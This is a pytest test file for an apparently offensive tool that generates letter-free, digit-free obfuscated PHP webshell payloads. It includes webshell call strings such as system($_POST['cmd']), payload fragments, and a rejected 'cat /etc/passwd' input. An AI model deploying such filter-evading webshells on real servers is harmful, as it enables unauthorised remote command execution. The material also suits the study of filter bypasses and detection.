from __future__ import annotations

import re
import shutil
import subprocess

import pytest

from bash_evasiv_tui.constants import PHP_INCREMENT_CATEGORY
from bash_evasiv_tui.obfuscators.base import ObfuscationError
from bash_evasiv_tui.obfuscators.php_increment import (
    generate_php_increment_payload,
    parse_php_call,
)
from bash_evasiv_tui.recommender import Recommender
from bash_evasiv_tui.registry import Registry

NO_ALNUM = re.compile(r"[A-Za-z0-9]")


@pytest.mark.parametrize(
    ("call", "expected"),
    [
        ("assert($_POST['_'])", ("ASSERT", "_POST", "_")),
        ("system($_POST['cmd'])", ("SYSTEM", "_POST", "cmd")),
        ("\\system($_POST['cmd'])", ("SYSTEM", "_POST", "cmd")),
        ('print_r($_REQUEST["x9"])', ("PRINT_R", "_REQUEST", "x9")),
        ("printf($_COOKIE['_x'])", ("PRINTF", "_COOKIE", "_x")),
        ("md5($_GET['123'])", ("MD5", "_GET", "123")),
        # eval is a language construct, not a variable function.  On PHP 7
        # string assert is the equivalent execution primitive, so eval maps to
        # ASSERT and follows the same generated call shape.
        ("eval($_POST['_'])", ("ASSERT", "_POST", "_")),
    ],
)
def test_parse_complete_php_call(call: str, expected: tuple[str, str, str]) -> None:
    assert parse_php_call(call) == expected


def test_whitespace_semicolon_and_at_prefix_are_accepted() -> None:
    assert parse_php_call("  system ( $_POST [ 'cmd' ] ) ;  ") == ("SYSTEM", "_POST", "cmd")
    assert parse_php_call('@print_r($_REQUEST["x"])') == ("PRINT_R", "_REQUEST", "x")
    assert generate_php_increment_payload("eval($_POST['_'])") == generate_php_increment_payload(
        "assert($_POST['_'])"
    )


@pytest.mark.parametrize(
    "call",
    [
        "cat /etc/passwd",
        "assert($_post['_'])",
        "assert($_POST[''])",
        "assert($_POST['a-b'])",
        "assert($_POST['a b'])",
        "assert($_POST['_'], 1)",
        "assert($_POST['_']); echo 1;",
        "assert($_POST[$_GET['x']])",
        "echo($_POST['x'])",
        "include($_POST['x'])",
        "@eval($_POST['x']) . 'x'",
    ],
)
def test_invalid_or_unsupported_calls_are_rejected(call: str) -> None:
    with pytest.raises(ObfuscationError):
        generate_php_increment_payload(call)


def test_generated_payload_is_no_alnum_and_well_formed() -> None:
    for call in (
        "assert($_POST['_'])",
        "system($_POST['cmd'])",
        'print_r($_REQUEST["x9"])',
        "eval($_GET['x'])",
        "md5($_POST['123'])",
        "@printf($_COOKIE['_x']);",
    ):
        payload = generate_php_increment_payload(call)
        assert payload
        assert NO_ALNUM.search(payload) is None, (call, payload)
        assert payload.startswith('$_=[];$_=@"$_";$__=$_[((![])-(![]))];')
        assert payload.endswith("$_=$$______;$_____($_[$_______]);")
        assert "<?php" not in payload
        assert " " not in payload and "\n" not in payload
        assert payload.count("$____++") > 0


def test_generated_payload_differs_with_input() -> None:
    assert generate_php_increment_payload("assert($_POST['_'])") != generate_php_increment_payload(
        "system($_POST['cmd'])"
    )
    assert generate_php_increment_payload("assert($_POST['_'])") != generate_php_increment_payload(
        "assert($_GET['_'])"
    )
    assert generate_php_increment_payload("assert($_POST['x'])") != generate_php_increment_payload(
        "assert($_POST['X'])"
    )
    assert generate_php_increment_payload("assert($_POST['x1'])") != generate_php_increment_payload(
        "assert($_POST['x2'])"
    )


def test_php_increment_plugin_metadata_registry_and_recommendation(registry: Registry) -> None:
    plugin = registry.get("php_increment")
    assert plugin is not None
    assert plugin.category == PHP_INCREMENT_CATEGORY
    assert set(plugin.shell_compatibility) == {"bash", "sh", "dash", "zsh"}
    assert plugin.requires == ["php"]
    assert "eval" in plugin.risk_note and "PHP 8" in plugin.risk_note
    assert plugin.example and NO_ALNUM.search(plugin.example) is None
    assert registry.by_category[PHP_INCREMENT_CATEGORY] == [plugin]
    assert [letter for letter, name, _hint, _items in registry.categories() if name == PHP_INCREMENT_CATEGORY] == ["J"]
    # There is no static PHP template anymore; generation comes from the input.
    assert "webshell_php_increment" not in registry.template_by_id
    assert all("PHP" not in template.command for template in registry.templates)
    assert registry.strategy_by_id["php_increment"].steps == ("php_increment",)

    result = Recommender(registry).recommend(
        ["digits_filtered"], "bash", "assert($_POST['_'])"
    )
    assert "php_increment" in [item.technique_id for item in result.items]

    payload = plugin.obfuscate("assert($_POST['_'])")
    warnings = Recommender(registry).analyze_conflicts(
        ["php_increment"], ["single_quote_filtered"], payload
    )
    assert any(
        "单引号被过滤" in warning and "自增马" in warning and "冲突" in warning
        for warning in warnings
    )


def test_php_increment_no_alnum_payload_passes_php_lint() -> None:
    php = shutil.which("php")
    if php is None:
        pytest.skip("php CLI not available")
    for call in (
        "assert($_POST['_'])",
        "system($_POST['cmd'])",
        'print_r($_REQUEST["x9"])',
        "eval($_GET['x'])",
        "md5($_POST['123'])",
    ):
        payload = generate_php_increment_payload(call)
        # The real payload has no <?php tag by design; the linter harness adds
        # one so the fragment is parsed as a PHP program.  This only lints.
        result = subprocess.run(
            [php, "-l"],
            input="<?php " + payload + "\n",
            text=True,
            capture_output=True,
            timeout=10,
        )
        assert result.returncode == 0, (call, payload, result.stderr)
